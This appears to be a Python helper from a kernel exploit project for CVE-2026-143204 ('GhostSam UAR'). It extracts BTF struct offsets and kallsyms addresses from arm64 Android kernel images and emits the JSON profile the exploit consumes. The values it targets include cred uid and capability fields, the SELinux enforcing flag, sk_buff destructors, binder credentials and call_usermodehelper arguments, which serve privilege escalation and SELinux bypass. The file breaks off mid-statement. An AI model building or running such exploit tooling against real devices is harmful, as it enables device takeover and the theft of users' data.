#!/usr/bin/env python3
# SPDX-License-Identifier: MIT
#
# Build a GhostSam UAR (CVE-2026-143204) runtime kernel profile from a target
# arm64 kernel image and its kallsyms dump.
#
# BTF parsing adapted from kxray (MIT License):
#   Copyright (c) 2026 genksome
#   https://github.com/genksome/kxray  (work/kxray/kxray/btf.py)
# Fixes over the original: ENUM64 entries are 12 bytes each and FLOAT carries
# no trailing payload, so the type stream stays aligned for the whole blob.
#
# The emitted JSON keys are the flat key set of
# work/CVE-2026-143204-AwesomeHyper/src/profile.c.  See the key order in
# PROFILE_FIELDS below, kept in the same order as struct cve143204_profile.

from __future__ import annotations

import argparse
import json
import re
import struct
import sys
from pathlib import Path

CVE = "CVE-2026-143204"
ARCH = "arm64"

BOOT_MAGIC = b"ANDROID!"
BOOT_KERNEL_OFFSET = 4096

BTF_MAGIC = 0xEB9F
BTF_KIND_INT = 1
BTF_KIND_PTR = 2
BTF_KIND_ARRAY = 3
BTF_KIND_STRUCT = 4
BTF_KIND_UNION = 5
BTF_KIND_ENUM = 6
BTF_KIND_FWD = 7
BTF_KIND_TYPEDEF = 8
BTF_KIND_VOLATILE = 9
BTF_KIND_CONST = 10
BTF_KIND_RESTRICT = 11
BTF_KIND_FUNC = 12
BTF_KIND_FUNC_PROTO = 13
BTF_KIND_VAR = 14
BTF_KIND_DATASEC = 15
BTF_KIND_FLOAT = 16
BTF_KIND_DECL_TAG = 17
BTF_KIND_TYPE_TAG = 18
BTF_KIND_ENUM64 = 19

_WRAPPER_KINDS = (
    BTF_KIND_TYPEDEF,
    BTF_KIND_VOLATILE,
    BTF_KIND_CONST,
    BTF_KIND_RESTRICT,
    BTF_KIND_TYPE_TAG,
)

KERNEL_VA_MIN = 0xFFFFFF8000000000
KERNEL_VA_MAX = 0xFFFFFFFFFFFFFFFF

PAGE_SIZE = 4096
SLIDE_ALIGN = 0x200000
SLIDE_MIN = 0xF8FE00000
SLIDE_MAX = 0x2EAFA00000
HEAP_VA_MIN = 0xFFFFFF8000000000
HEAP_VA_MAX = 0xFFFFFFC000000000
BINDER_OBJ_ALIGN = 1024

# Profile symbol table: (json key, kallsyms name, required, fallback names).
PROFILE_SYMBOLS = [
    ("sym_anon_pipe_buf_ops", "anon_pipe_buf_ops", True, ()),
    ("sym_sock_ofree", "sock_ofree", True, ()),
    ("sym_selinux_state", "selinux_state", True, ()),
    ("sym_module_notify_list", "module_notify_list", True, ()),
    ("sym_tracepoint_sys_exit", "tracepoint_sys_exit", True,
     ("__tracepoint_sys_exit",)),
    ("sym_user_page_pipe_buf_ops", "user_page_pipe_buf_ops", False, ()),
    ("sym_sock_rmem_free", "sock_rmem_free", False, ()),
    ("sym_sock_wfree", "sock_wfree", False, ()),
    ("sym_sock_def_wakeup", "sock_def_wakeup", False, ()),
    ("sym_aio_poll_wake", "aio_poll_wake", False, ()),
    ("sym_call_usermodehelper_exec_work", "call_usermodehelper_exec_work",
     False, ()),
]

# Extra kallsyms lookups that are checked but are not profile JSON keys.
EXTRA_REQUIRED_SYMBOLS = [
    "system_unbound_wq",
    "call_usermodehelper_exec_work",
    "init_task",
    "root_task_group",
    "misc_list",
]
EXTRA_OPTIONAL_SYMBOLS = [
    ("sock_rfree", ()),
    ("__sock_wfree", ()),
]

# Ordered (key, is_string) table mirroring src/profile.c's pj_nums/pj_strs
# and the field order of struct cve143204_profile.
PROFILE_FIELDS = [
    ("format", False),
    ("cve", True),
    ("release", True),
    ("arch", True),
    ("label", True),
    ("verified", False),
    ("page_size", False),
    ("slide_align", False),
    ("slide_min", False),
    ("slide_max", False),
    ("sym_anon_pipe_buf_ops", False),
    ("sym_sock_ofree", False),
    ("sym_selinux_state", False),
    ("sym_module_notify_list", False),
    ("sym_tracepoint_sys_exit", False),
    ("heap_va_min", False),
    ("heap_va_max", False),
    ("cred_uid_off", False),
    ("cred_euid_off", False),
    ("cred_securebits_off", False),
    ("cred_cap_effective_off", False),
    ("cred_cap_bset_off", False),
    ("selinux_enforcing_off", False),
    ("sk_omem_alloc_off", False),
    ("tcp_ooo_queue_off", False),
    ("tracepoint_funcs_off", False),
    ("module_notify_head_off", False),
    ("phle_kobj_delta", False),
    ("txopt_size", False),
    ("skb_sk_off", False),
    ("skb_destructor_off", False),
    ("skb_fclone_byte_off", False),
    ("skb_truesize_off", False),
    ("skb_users_off", False),
    ("fclones_skb2_off", False),
    ("fclones_ref_off", False),
    ("binder_pid_off", False),
    ("binder_cred_off", False),
    ("binder_self_off", False),
    ("binder_obj_align", False),
    ("pipe_buffer_size", False),
    ("pipe_buffer_ops_off", False),
    ("sym_user_page_pipe_buf_ops", False),
    ("sym_sock_rmem_free", False),
    ("sym_sock_wfree", False),
    ("sym_sock_def_wakeup", False),
    ("sym_aio_poll_wake", False),
    ("sym_call_usermodehelper_exec_work", False),
    ("leak_use_vmsplice", False),
    ("struct_page_size", False),
    ("vmemmap_start", False),
    ("vmemmap_end", False),
    ("page_offset", False),
    ("sk_rmem_alloc_off", False),
    ("sk_wmem_alloc_off", False),
    ("sk_flags_off", False),
    ("sk_wq_off", False),
    ("sk_write_space_off", False),
    ("skb_refdst_off", False),
    ("skb_nfct_off", False),
    ("skb_active_extensions_off", False),
    ("skb_head_off", False),
    ("socket_wq_head_off", False),
    ("wait_func_off", False),
    ("wait_entry_off", False),
    ("poll_work_sched_back", False),
    ("poll_work_delta", False),
    ("work_func_off", False),
    ("sub_complete_off", False),
    ("sub_path_off", False),
    ("sub_argv_off", False),
    ("sub_envp_off", False),
    ("sub_wait_off", False),
    ("completion_task_list_off", False),
    ("fast_stage_a_map", False),
    ("fast_stage_a_spec", False),
    ("fast_stage_a_attempts", False),
    ("fast_stage_b_spec", False),
    ("fast_stage_c_spec", False),
    ("fast_write_attempts", False),
]

# 64-bit fields; every other numeric key is an unsigned int offset.
ULL_KEYS = {
    "slide_align", "slide_min", "slide_max",
    "sym_anon_pipe_buf_ops", "sym_sock_ofree", "sym_selinux_state",
    "sym_module_notify_list", "sym_tracepoint_sys_exit",
    "heap_va_min", "heap_va_max",
    "sym_user_page_pipe_buf_ops", "sym_sock_rmem_free", "sym_sock_wfree",
    "sym_sock_def_wakeup", "sym_aio_poll_wake",
    "sym_call_usermodehelper_exec_work",
    "vmemmap_start", "vmemmap_end", "page_offset",
}

STRING_LIMITS = {
    "cve": 31,
    "release": 127,
    "arch": 31,
    "label": 95,
    "chain": 31,
}

# BTF-derived small offsets that are allowed to be zero in a valid profile.
ZERO_OK_OFFSETS = {"selinux_enforcing_off", "phle_kobj_delta"}

REQUIRED_NONZERO_OFFSETS = [
    "cred_uid_off", "cred_euid_off", "cred_securebits_off",
    "cred_cap_effective_off", "cred_cap_bset_off",
    "sk_omem_alloc_off", "tcp_ooo_queue_off", "tracepoint_funcs_off",
    "txopt_size", "skb_sk_off", "skb_destructor_off", "skb_fclone_byte_off",
    "skb_truesize_off", "skb_users_off", "fclones_skb2_off",
    "fclones_ref_off", "binder_pid_off", "binder_cred_off",
    "binder_self_off", "binder_obj_align", "pipe_buffer_size",
    "pipe_buffer_ops_off",
]


class ProfileError(Exception):
    """Raised when the kernel does not yield a valid UAR profile."""


class BtfError(ProfileError):
    """Raised when the BTF blob cannot be located or parsed."""


# --------------------------------------------------------------------------
# Kernel image loading (raw Image / vmlinux / Android boot v3/v4)
# --------------------------------------------------------------------------

def parse_boot_image(data: bytes) -> tuple[bytes, dict]:
    """Extract the raw kernel from an Android boot v3/v4 image."""
    if len(data) < 44 or data[:8] != BOOT_MAGIC:
        raise ProfileError("not an Android boot image (bad magic)")
    kernel_size = struct.unpack_from("<I", data, 8)[0]
    header_version = struct.unpack_from("<I", data, 40)[0]
    if header_version not in (3, 4):
        raise ProfileError(
            f"unsupported Android boot header version {header_version} "
            "(only v3/v4 supported)")
    if kernel_size == 0:
        raise ProfileError("boot image has kernel_size 0")
    if BOOT_KERNEL_OFFSET + kernel_size > len(data):
        raise ProfileError(
            f"boot kernel_size {kernel_size} exceeds image size {len(data)}")
    kernel = data[BOOT_KERNEL_OFFSET:BOOT_KERNEL_OFFSET + kernel_size]
    meta = {
        "boot_version": header_version,
        "kernel_offset": BOOT_KERNEL_OFFSET,
        "kernel_size": kernel_size,
    }
    return kernel, meta


def load_kernel(path: str | Path) -> tuple[bytes, dict]:
    """Return raw kernel bytes and metadata (handles boot.img automatically)."""
    data = Path(path).read_bytes()
    if data[:8] == BOOT_MAGIC:
        kernel, meta = parse_boot_image(data)
        meta["source"] = "android-boot"
        return kernel, meta
    if data[:4] == b"\x7fELF":
        source = "vmlinux"
    else:
        source = "raw-image"
    return data, {"source": source, "kernel_size": len(data)}


def extract_release(kernel: bytes) -> str | None:
    """Find the Linux version string embedded in the kernel image."""
    m = re.search(rb"Linux version ([^\s\x00]+)", kernel)
    if not m:
        return None
    return m.group(1).decode("ascii", "replace")


# --------------------------------------------------------------------------
# BTF (adapted from kxray, MIT)
# --------------------------------------------------------------------------

class BtfMember:
    __slots__ = ("name", "type_id", "raw_offset")

    def __init__(self, name: str, type_id: int, raw_offset: int):
        self.name = name
        self.type_id = type_id
        self.raw_offset = raw_offset

    @property
    def bit_offset(self) -> int:
        return self.raw_offset & 0xFFFFFF

    @property
    def bitfield_size(self) -> int:
        return (self.raw_offset >> 24) & 0xFF

    @property
    def byte_offset(self) -> int:
        return self.bit_offset // 8


class BtfType:
    __slots__ = ("id", "name", "kind", "name_off", "size_or_type",
                 "kind_flag", "vlen", "members")

    def __init__(self, tid: int, name_off: int, info: int, size_or_type: int):
        self.id = tid
        self.name_off = name_off
        self.kind = (info >> 24) & 0x1F
        self.kind_flag = (info >> 31) & 1
        self.vlen = info & 0xFFFF
        self.size_or_type = size_or_type
        self.name = ""
        self.members: list[BtfMember] = []


class Btf:
    def __init__(self, header_offset: int, header_len: int, strings: bytes):
        self.header_offset = header_offset
        self.header_len = header_len
        self.strings = strings
        self.types: list[BtfType | None] = [None]

    def string(self, off: int) -> str:
        if off >= len(self.strings):
            return ""
        end = self.strings.find(b"\x00", off)
        if end < 0:
            end = len(self.strings)
        return self.strings[off:end].decode("utf-8", "replace")


_BTF_EXTRA_SIZE = {
    BTF_KIND_INT: 4,
    BTF_KIND_PTR: 0,
    BTF_KIND_ARRAY: 12,
    BTF_KIND_ENUM: None,       # 8 * vlen
    BTF_KIND_FWD: 0,
    BTF_KIND_TYPEDEF: 0,
    BTF_KIND_VOLATILE: 0,
    BTF_KIND_CONST: 0,
    BTF_KIND_RESTRICT: 0,
    BTF_KIND_FUNC: 0,
    BTF_KIND_FUNC_PROTO: None,  # 8 * vlen
    BTF_KIND_VAR: 4,
    BTF_KIND_DATASEC: None,     # 12 * vlen
    BTF_KIND_FLOAT: 0,
    BTF_KIND_DECL_TAG: 4,
    BTF_KIND_TYPE_TAG: 0,
    BTF_KIND_ENUM64: None,      # 12 * vlen
}


def parse_btf(data: bytes, offset: int) -> Btf:
    """Parse one BTF blob starting at `offset`."""
    if offset + 24 > len(data):
        raise BtfError(f"BTF header at 0x{offset:x} runs past end of file")
    magic, version, flags, hdr_len, type_off, type_len, str_off, str_len = \
        struct.unpack_from("<HBBIIIII", data, offset)
    if magic != BTF_MAGIC or version != 1:
        raise BtfError(f"bad BTF magic/version at 0x{offset:x}")
    if hdr_len not in (24, 28, 32):
        raise BtfError(f"unsupported BTF header length {hdr_len}")
    if type_len == 0 or str_len == 0:
        raise BtfError("empty BTF type or string section")
    type_base = offset + hdr_len + type_off
    str_base = offset + hdr_len + str_off
    type_end = type_base + type_len
    if type_end > len(data) or str_base + str_len > len(data):
        raise BtfError("BTF sections exceed file bounds")
    btf = Btf(offset, hdr_len, data[str_base:str_base + str_len])

    pos = type_base
    tid = 1
    string_cache: dict[int, str] = {0: ""}

    def s(off: int) -> str:
        if off in string_cache:
            return string_cache[off]
        val = btf.string(off)
        string_cache[off] = val
        return val

    while pos < type_end:
        if pos + 12 > type_end:
            raise BtfError(f"BTF type {tid} header truncated")
        name_off, info, size_or_type = struct.unpack_from("<III", data, pos)
        pos += 12
        t = BtfType(tid, name_off, info, size_or_type)
        kind = t.kind
        vlen = t.vlen
        t.name = s(name_off)
        if kind == 0 or kind > BTF_KIND_ENUM64:
            raise BtfError(f"BTF type {tid} has invalid kind {kind}")

        if kind in (BTF_KIND_STRUCT, BTF_KIND_UNION):
            if pos + 12 * vlen > type_end:
                raise BtfError(f"BTF type {tid} members truncated")
            members = []
            for _ in range(vlen):
                mno, mtid, moff = struct.unpack_from("<III", data, pos)
                pos += 12
                members.append(BtfMember(s(mno), mtid, moff))
            t.members = members
        else:
            extra = _BTF_EXTRA_SIZE[kind]
            if extra is None:
                if kind == BTF_KIND_ENUM:
                    extra = 8 * vlen
                elif kind == BTF_KIND_FUNC_PROTO:
                    extra = 8 * vlen
                elif kind == BTF_KIND_DATASEC:
                    extra = 12 * vlen
                else:  # BTF_KIND_ENUM64
                    extra = 12 * vlen
            pos += extra
            if pos > type_end:
                raise BtfError(f"BTF type {tid} payload truncated")

        btf.types.append(t)
        tid += 1

    if pos != type_end:
        raise BtfError("BTF type stream did not end on a record boundary")
    return btf


def find_btf_candidates(data: bytes) -> list[int]:
    """Return offsets that carry a structurally valid BTF header."""
    out = []
    needle = struct.pack("<H", BTF_MAGIC)
    pos = 0
    n = len(data)
    while True:
        pos = data.find(needle, pos)
        if pos < 0:
            break
        if pos + 24 <= n and data[pos + 2] == 1:
            hdr_len = struct.unpack_from("<I", data, pos + 4)[0]
            type_off, type_len, str_off, str_len = \
                struct.unpack_from("<IIII", data, pos + 8)
            if (hdr_len in (24, 28, 32) and
                    0 < type_len <= 64 * 1024 * 1024 and
                    0 < str_len <= 16 * 1024 * 1024 and
                    pos + hdr_len + type_off + type_len <= n and
                    pos + hdr_len + str_off + str_len <= n):
                out.append(pos)
        pos += 2
    return out


def load_btf(kernel: bytes) -> Btf:
    """Locate and parse the first usable BTF blob in the kernel image."""
    errors = []
    for off in find_btf_candidates(kernel):
        try:
            btf = parse_btf(kernel, off)
        except BtfError as exc:
            errors.append(str(exc))
            continue
        # A real vmlinux BTF contains these; a false positive won't parse far.
        if _find_struct(btf, "cred") is not None:
            return btf
        errors.append(f"BTF at 0x{off:x} lacks struct cred")
    detail = f" ({'; '.join(errors)})" if errors else ""
    raise BtfError(f"no usable BTF blob found in kernel image{detail}")


def _find_struct(btf: Btf, name: str) -> BtfType | None:
    for t in btf.types:
        if t is not None and t.kind == BTF_KIND_STRUCT and t.name == name:
            return t
    return None


def _find_union(btf: Btf, name: str) -> BtfType | None:
    for t in btf.types:
        if t is not None and t.kind == BTF_KIND_UNION and t.name == name:
            return t
    return None


def _find_type(btf: Btf, name: str) -> BtfType | None:
    s = _find_struct(btf, name)
    if s is not None:
        return s
    return _find_union(btf, name)


def _resolve_aggregate(btf: Btf, type_id: int,
                       _seen: set[int] | None = None) -> BtfType | None:
    """Follow typedef/qualifier wrappers to a struct or union."""
    seen = _seen or set()
    while 0 < type_id < len(btf.types):
        if type_id in seen:
            return None
        seen.add(type_id)
        t = btf.types[type_id]
        if t is None:
            return None
        if t.kind in (BTF_KIND_STRUCT, BTF_KIND_UNION):
            return t
        if t.kind in _WRAPPER_KINDS:
            type_id = t.size_or_type
            continue
        return None
    return None


def _find_member(btf: Btf, agg: BtfType, name: str,
                 _seen: set[int] | None = None) -> BtfMember | None:
    """Find a member, descending into anonymous struct/union members."""
    seen = _seen if _seen is not None else set()
    if agg.id in seen:
        return None
    seen.add(agg.id)
    for m in agg.members:
        if m.name == name:
            return m
    for m in agg.members:
        if m.name:
            continue
        sub = _resolve_aggregate(btf, m.type_id)
        if sub is None:
            continue
        found = _find_member(btf, sub, name, seen)
        if found is not None:
            return found
    return None


def _anon_offset(btf: Btf, agg: BtfType, name: str,
                 _seen: set[int] | None = None) -> tuple[int, int] | None:
    """Return (byte offset, type_id) for a member, descending anonymous
    struct/union members."""
    seen = _seen if _seen is not None else set()
    if agg.id in seen:
        return None
    seen.add(agg.id)
    for m in agg.members:
        if m.name == name:
            return m.byte_offset, m.type_id
    for m in agg.members:
        if m.name:
            continue
        sub = _resolve_aggregate(btf, m.type_id)
        if sub is None:
            continue
        found = _anon_offset(btf, sub, name, seen)
        if found is not None:
            return m.byte_offset + found[0], found[1]
    return None


def member_offset(btf: Btf, struct_name: str, path: str | list[str]) -> int | None:
    """Byte offset of `path` (dotted or list) inside struct_name."""
    parts = path.split(".") if isinstance(path, str) else list(path)
    cur = _find_type(btf, struct_name)
    if cur is None:
        return None
    total = 0
    for i, part in enumerate(parts):
        found = _anon_offset(btf, cur, part)
        if found is None:
            return None
        off, mtid = found
        total += off
        if i < len(parts) - 1:
            nxt = _resolve_aggregate(btf, mtid)
            if nxt is None:
                return None
            cur = nxt
    return total


def struct_size(btf: Btf, name: str) -> int | None:
    t = _find_type(btf, name)
    return None if t is None else t.size_or_type


# --------------------------------------------------------------------------
# Offset derivation
# --------------------------------------------------------------------------

def _req(btf: Btf, struct_name: str, path: str) -> int:
    off = member_offset(btf, struct_name, path)
    if off is None:
        raise ProfileError(
            f"BTF is missing {struct_name}.{path} (unsupported kernel layout)")
    return off


def _opt(btf: Btf, struct_name: str, *paths: str) -> int:
    for p in paths:
        off = member_offset(btf, struct_name, p)
        if off is not None:
            return off
    return 0


def _req_size(btf: Btf, name: str) -> int:
    size = struct_size(btf, name)
    if size is None or size == 0:
        raise ProfileError(f"BTF is missing struct {name}")
    return size


def derive_offsets(btf: Btf) -> dict:
    """Derive every profile offset from BTF. Values are plain integers."""
    offs: dict[str, int] = {}

    # struct cred
    offs["cred_uid_off"] = _req(btf, "cred", "uid")
    offs["cred_euid_off"] = _req(btf, "cred", "euid")
    offs["cred_securebits_off"] = _req(btf, "cred", "securebits")
    offs["cred_cap_effective_off"] = _req(btf, "cred", "cap_effective")
    offs["cred_cap_bset_off"] = _req(btf, "cred", "cap_bset")

    # struct selinux_state
    offs["selinux_enforcing_off"] = _req(btf, "selinux_state", "enforcing")

    # struct sock / tcp_sock
    offs["sk_omem_alloc_off"] = _req(btf, "sock", "sk_omem_alloc")
    offs["tcp_ooo_queue_off"] = _req(btf, "tcp_sock", "out_of_order_queue")

    # struct tracepoint / blocking_notifier_head (module_notify_list)
    offs["tracepoint_funcs_off"] = _req(btf, "tracepoint", "funcs")
    offs["module_notify_head_off"] = _req(
        btf, "blocking_notifier_head", "head")

    # vivo-only hooks_defend kprobe delta; not used on Samsung.
    offs["phle_kobj_delta"] = 0

    # struct ipv6_txoptions
    offs["txopt_size"] = _req_size(btf, "ipv6_txoptions")

    # struct sk_buff
    offs["skb_sk_off"] = _req(btf, "sk_buff", "sk")
    offs["skb_destructor_off"] = _req(btf, "sk_buff", "destructor")
    offs["skb_fclone_byte_off"] = _req(btf, "sk_buff", "fclone")
    offs["skb_truesize_off"] = _req(btf, "sk_buff", "truesize")
    offs["skb_users_off"] = _req(btf, "sk_buff", "users")

    # struct sk_buff_fclones
    offs["fclones_skb2_off"] = _req(btf, "sk_buff_fclones", "skb2")
    offs["fclones_ref_off"] = _req(btf, "sk_buff_fclones", "fclone_ref")

    # struct binder_proc
    offs["binder_pid_off"] = _req(btf, "binder_proc", "pid")
    offs["binder_cred_off"] = _req(btf, "binder_proc", "cred")
    offs["binder_self_off"] = _req(
        btf, "binder_proc", ["freeze_wait", "head"])
    offs["binder_obj_align"] = BINDER_OBJ_ALIGN

    # struct pipe_buffer
    offs["pipe_buffer_size"] = _req_size(btf, "pipe_buffer")
    offs["pipe_buffer_ops_off"] = _req(btf, "pipe_buffer", "ops")

    # Optional fields from the upstream struct (used by the 6.18.21 chain;
    # derived here for completeness, zero when not present in BTF).
    offs["leak_use_vmsplice"] = 0
    offs["struct_page_size"] = struct_size(btf, "page") or 0
    offs["vmemmap_start"] = 0
    offs["vmemmap_end"] = 0
    offs["page_offset"] = 0

    offs["sk_rmem_alloc_off"] = _opt(
        btf, "sock", "sk_rmem_alloc", "sk_backlog.rmem_alloc")
    offs["sk_wmem_alloc_off"] = _opt(btf, "sock", "sk_wmem_alloc")
    offs["sk_flags_off"] = _opt(
        btf, "sock", "sk_flags", "__sk_common.skc_flags")
    offs["sk_wq_off"] = _opt(btf, "sock", "sk_wq")
    offs["sk_write_space_off"] = _opt(btf, "sock", "sk_write_space")

    offs["skb_refdst_off"] = _opt(btf, "sk_buff", "_skb_refdst")
    offs["skb_nfct_off"] = _opt(btf, "sk_buff", "_nfct")
    offs["skb_active_extensions_off"] = _opt(
        btf, "sk_buff", "active_extensions")
    offs["skb_head_off"] = _opt(btf, "sk_buff", "head")

    offs["socket_wq_head_off"] = _opt(
        btf, "socket_wq", ["wait", "head"])
    offs["wait_func_off"] = _opt(btf, "wait_queue_entry", "func")
    offs["wait_entry_off"] = _opt(btf, "wait_queue_entry", "entry")
    # 6.18.21 poll/socket private-work deltas: not derivable from BTF.
    offs["poll_work_sched_back"] = 0
    offs["poll_work_delta"] = 0
    offs["work_func_off"] = _opt(btf, "work_struct", "func")
    offs["sub_complete_off"] = _opt(btf, "subprocess_info", "complete")
    offs["sub_path_off"] = _opt(btf, "subprocess_info", "path")
    offs["sub_argv_off"] = _opt(btf, "subprocess_info", "argv")
    offs["sub_envp_off"] = _opt(btf, "subprocess_info", "envp")
    offs["sub_wait_off"] = _opt(btf, "subprocess_info", "wait")
    offs["completion_task_list_off"] = _opt(
        btf, "completion", ["wait", "task_list"])

    return offs


def reference_offsets(btf: Btf) -> dict:
    """Offsets not stored in the profile, for the summary report."""
    return {
        "task_struct.sched_class": _opt(btf, "task_struct", "sched_class"),
    }


# --------------------------------------------------------------------------
# kallsyms
# --------------------------------------------------------------------------

def parse_kallsyms(text: str) -> dict[str, int]:
    """Parse a `name 0xaddr` (or `0xaddr name`) kallsyms dump."""
    syms: dict[str, int] = {}
    for raw in text.splitlines():
        line = raw.strip()
        if not line or line.startswith("#"):
            continue
        parts = line.split()
        if len(parts) < 2:
            continue
        a, b = parts[0], parts[1]
        try:
            if a.lower().startswith("0x"):
                addr = int(a, 16)
                name = b
            else:
                addr = int(b, 16)
                name = a
        except ValueError:
            continue
        if name not in syms:
            syms[name] = addr
    return syms


def lookup_symbol(syms: dict[str, int], name: str,
                  fallbacks: tuple[str, ...] = ()) -> tuple[int | None, str | None]:
    for cand in (name,) + tuple(fallbacks):
        if cand in syms:
            return syms[cand], cand
    return None, None


def _check_va_range(key: str, name: str, value: int) -> None:
    if value == 0:
        raise ProfileError(f"symbol {name} for {key} resolved to 0")
    if not (KERNEL_VA_MIN <= value <= KERNEL_VA_MAX):
        raise ProfileError(
            f"symbol {name} for {key} = 0x{value:x} is outside the arm64 "
            f"kernel VA range [0x{KERNEL_VA_MIN:x}, 0x{KERNEL_VA_MAX:x}]")


def resolve_symbols(syms: dict[str, int]) -> dict:
    """Resolve profile symbols plus auxiliary lookups.

    Returns dict with keys: profile (key -> value), profile_names,
    profile_optional_missing, extra, extra_optional.
    """
    profile: dict[str, int] = {}
    names: dict[str, str] = {}
    missing_optional: list[str] = []

    for key, name, required, fallbacks in PROFILE_SYMBOLS:
        addr, found = lookup_symbol(syms, name, fallbacks)
        if addr is None:
            if required:
                raise ProfileError(
                    f"required symbol '{name}' not found in kallsyms dump")
            profile[key] = 0
            missing_optional.append(name)
            continue
        _check_va_range(key, found or name, addr)
        profile[key] = addr
        names[key] = found or name

    extra: dict[str, int] = {}
    for name in EXTRA_REQUIRED_SYMBOLS:
        addr = syms.get(name)
        if addr is None:
            raise ProfileError(
                f"required symbol '{name}' not found in kallsyms dump")
        _check_va_range(name, name, addr)
        extra[name] = addr

    extra_optional: dict[str, int] = {}
    for name, fallbacks in EXTRA_OPTIONAL_SYMBOLS:
        addr, found = lookup_symbol(syms, name, fallbacks)
        if addr is None:
            extra_optional[name] = 0
            continue
        if not (KERNEL_VA_MIN <= addr <= KERNEL_VA_MAX):
            raise ProfileError(
                f"optional symbol {found} = 0x{addr:x} is outside the arm64 "
                "kernel VA range")
        extra_optional[name] = addr

    return {
        "profile": profile,
        "names": names,
        "missing_optional": missing_optional,
        "extra": extra,
        "extra_optional": extra_optional,
    }


# --------------------------------------------------------------------------
# Profile assembly / validation
# --------------------------------------------------------------------------

def build_profile(btf: Btf, syms: dict[str, int], *, series: str, label: str,
                  build: str, release: str | None = None,
                  embedded_release: str | None = None,
                  allow_mismatch: bool = False,
                  verified: bool = False,
                  chain: str = "",
                  slide_align: int | None = None,
                  slide_min: int | None = None,
                  slide_max: int | None = None,
                  vmemmap_start: int = 0,
                  vmemmap_end: int = 0,
                  page_offset: int = 0,
                  fast_stage_a_map: int = 0,
                  fast_stage_a_spec: int = 0,
                  fast_stage_a_attempts: int = 0,
                  fast_stage_b_spec: int = 0,
                  fast_stage_c_spec: int = 0,
                  fast_write_attempts: int = 0) -> tuple[dict, dict]:
    """Assemble the flat profile dict plus a summary dict."""
    embedded = embedded_release
    if embedded is None:
        raise ProfileError(
            "no 'Linux version ...' string found in kernel image")

    if release is None:
        final_release = embedded
    else:
        final_release = release
        if release != embedded and not allow_mismatch:
            raise ProfileError(
                f"release mismatch: --release '{release}' != kernel "
                f"embedded '{embedded}' (use --allow-mismatch to override)")

    if not series:
        raise ProfileError("--series must not be empty")
    if not label:
        raise ProfileError("--label must not be empty")
    if not build:
        raise ProfileError("--build must not be empty")
    if len(final_release) > STRING_LIMITS["release"]:
        raise ProfileError("release string too long for profile (max 127)")

    offs = derive_offsets(btf)
    offs["vmemmap_start"] = vmemmap_start
    offs["vmemmap_end"] = vmemmap_end
    offs["page_offset"] = page_offset
    if chain == "umh-61821":
        poll_wait = _req(btf, "poll_iocb", "wait")
        poll_work = _req(btf, "poll_iocb", "work")
        poll_sched = _req(btf, "poll_iocb", "work_scheduled")
        if poll_work <= poll_wait or poll_wait <= poll_sched:
            raise ProfileError("bad poll_iocb work/wait geometry")
        offs["poll_work_delta"] = poll_work - poll_wait
        offs["poll_work_sched_back"] = poll_wait - poll_sched
        offs["leak_use_vmsplice"] = 1
    resolved = resolve_symbols(syms)

    profile: dict = {}
    for key, is_str in PROFILE_FIELDS:
        if is_str:
            if key == "cve":
                profile[key] = CVE
            elif key == "release":
                profile[key] = final_release
            elif key == "arch":
                profile[key] = ARCH
            elif key == "label":
                profile[key] = label
            else:
                profile[key] = ""
            continue
        if key in offs:
            profile[key] = offs[key]
        elif key in resolved["profile"]:
            profile[key] = resolved["profile"][key]
        elif key == "format":
            profile[key] = 1
        elif key == "verified":
            profile[key] = 1 if verified else 0
        elif key == "page_size":
            profile[key] = PAGE_SIZE
        elif key == "slide_align":
            profile[key] = SLIDE_ALIGN if slide_align is None else slide_align
        elif key == "slide_min":
            profile[key] = SLIDE_MIN if slide_min is None else slide_min
        elif key == "slide_max":
            profile[key] = SLIDE_MAX if slide_max is None else slide_max
        elif key == "heap_va_min":
            profile[key] = HEAP_VA_MIN
        elif key == "heap_va_max":
            profile[key] = HEAP_VA_MAX
        elif key == "fast_stage_a_map":
            profile[key] = fast_stage_a_map
        elif key == "fast_stage_a_spec":
            profile[key] = fast_stage_a_spec
        elif key == "fast_stage_a_attempts":
            profile[key] = fast_stage_a_attempts
        elif key == "fast_stage_b_spec":
            profile[key] = fast_stage_b_spec
        elif key == "fast_stage_c_spec":
            profile[key] = fast_stage_c_spec
        elif key == "fast_write_attempts":
            profile[key] = fast_write_attempts
        else:
            raise ProfileError(f"internal: unhandled profile key {key}")
    if chain:
        profile["chain"] = chain

    validate_profile(profile)

    summary = {
        "series": series,
        "build": build,
        "label": label,
        "release": final_release,
        "embedded_release": embedded,
        "verified": 1 if verified else 0,
        "offsets": offs,
        "symbols": resolved["profile"],
        "symbol_names": resolved["names"],
        "symbols_missing_optional": resolved["missing_optional"],
        "extra_symbols": resolved["extra"],
        "extra_optional_symbols": resolved["extra_optional"],
        "reference": reference_offsets(btf),
        "btf_types": len(btf.types) - 1,
        "btf_offset": btf.header_offset,
    }
    return profile, summary


def _num(profile: dict, key: str) -> int:
    v = profile.get(key)
    if v is None:
        raise ProfileError(f"missing profile key: {key}")
    if isinstance(v, bool):
        raise ProfileError(f"bad boolean for {key}")
    if isinstance(v, int):
        return v
    if isinstance(v, str):
        try:
            return int(v, 0)
        except ValueError:
            raise ProfileError(f"bad number for {key}: {v!r}") from None
    raise ProfileError(f"bad value type for {key}")


def validate_profile(profile: dict) -> None:
    """Validate a profile dict (JSON keys or internal form)."""
    for key, is_str in PROFILE_FIELDS:
        if key not in profile:
            raise ProfileError(f"missing profile key: {key}")
        if is_str:
            val = profile[key]
            if not isinstance(val, str):
                raise ProfileError(f"profile key {key} must be a string")
            if key in ("cve", "release", "arch", "label") and not val:
                raise ProfileError(f"missing profile key: {key}")
            if len(val) > STRING_LIMITS[key]:
                raise ProfileError(f"value too long for {key}")
    if "chain" in profile and not isinstance(profile["chain"], str):
        raise ProfileError("profile key chain must be a string")
    if len(profile.get("chain", "")) > STRING_LIMITS["chain"]:
        raise ProfileError("value too long for chain")

    vals = {key: _num(profile, key) for key, is_str in PROFILE_FIELDS
            if not is_str}
    for key in vals:
        maxv = 0xFFFFFFFFFFFFFFFF if key in ULL_KEYS else 0xFFFFFFFF
        if vals[key] < 0 or vals[key] > maxv:
            raise ProfileError(f"number out of range for {key}")

    if vals["format"] != 1:
        raise ProfileError(f"unsupported profile format {vals['format']}")
    if profile["cve"] != CVE:
        raise ProfileError(f"profile cve mismatch: {profile['cve']}")
    if profile["arch"] not in ("arm64", "aarch64"):
        raise ProfileError(f"unsupported profile arch: {profile['arch']}")

    page = vals["page_size"]
    if page < 4096 or page & (page - 1):
        raise ProfileError(f"bad page_size {page}")

    align = vals["slide_align"]
    smin, smax = vals["slide_min"], vals["slide_max"]
    if (align == 0 or align & (align - 1) or smin >= smax or
